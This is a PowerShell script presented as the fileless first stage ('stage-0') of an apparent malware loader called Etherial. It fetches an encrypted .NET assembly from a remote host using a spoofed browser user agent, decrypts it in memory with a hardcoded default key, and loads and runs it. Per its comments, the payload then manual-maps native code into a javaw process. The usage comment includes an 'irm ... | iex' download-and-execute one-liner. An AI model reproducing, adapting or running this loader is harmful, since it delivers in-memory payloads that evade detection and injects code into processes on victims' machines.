# Etherial stage-0 — fileless bootstrap.
#
# Nothing is written to disk. The Stage1 assembly is fetched over HTTPS,
# decrypted in memory (AES-256-CBC, first 16 bytes are the IV) and loaded with
# Assembly.Load(byte[]). Stage1 then manual-maps the native payload into javaw.
#
# Run:
#   $env:ETHERIT_URL='https://host/Stage1.bin'
#   $env:ETHERIT_PASS='etherial-2026'
#   irm https://host/s0.ps1 | iex
#
# Optional: $env:ETHERIT_PID='12345' to target a specific process.

param(
    [string]$Url  = $env:ETHERIT_URL,
    [string]$Pass = $(if ($env:ETHERIT_PASS) { $env:ETHERIT_PASS } else { 'etherial-2026' }),
    [Alias('Pid')][string]$TargetPid = $env:ETHERIT_PID
)

$ErrorActionPreference = 'Stop'

if (-not $Url) { throw 'stage0: set $env:ETHERIT_URL (or pass -Url)' }

$wc = New-Object Net.WebClient
$wc.Headers.Add('User-Agent', 'Mozilla/5.0')
$blob = $wc.DownloadData($Url)
if ($blob.Length -lt 1024) { throw 'stage0: payload too small' }

$iv = New-Object byte[] 16
[Array]::Copy($blob, 0, $iv, 0, 16)
$ct = New-Object byte[] ($blob.Length - 16)
[Array]::Copy($blob, 16, $ct, 0, $ct.Length)

$sha = [Security.Cryptography.SHA256]::Create()
$key = $sha.ComputeHash([Text.Encoding]::UTF8.GetBytes($Pass))

$aes = New-Object Security.Cryptography.AesManaged
$aes.Mode    = [Security.Cryptography.CipherMode]::CBC
$aes.Padding = [Security.Cryptography.PaddingMode]::PKCS7
$aes.Key     = $key
$aes.IV      = $iv

$dec = $aes.CreateDecryptor()
$plain = $dec.TransformFinalBlock($ct, 0, $ct.Length)

$dec.Dispose(); $aes.Dispose(); $sha.Dispose()

$asm  = [Reflection.Assembly]::Load($plain)
$type = $asm.GetType('Etherial.Stage1', $true)

if ($TargetPid) { $type.GetMethod('RunWith').Invoke($null, (, [string[]]@("$TargetPid"))) }
else           { $type.GetMethod('Run').Invoke($null, @()) }
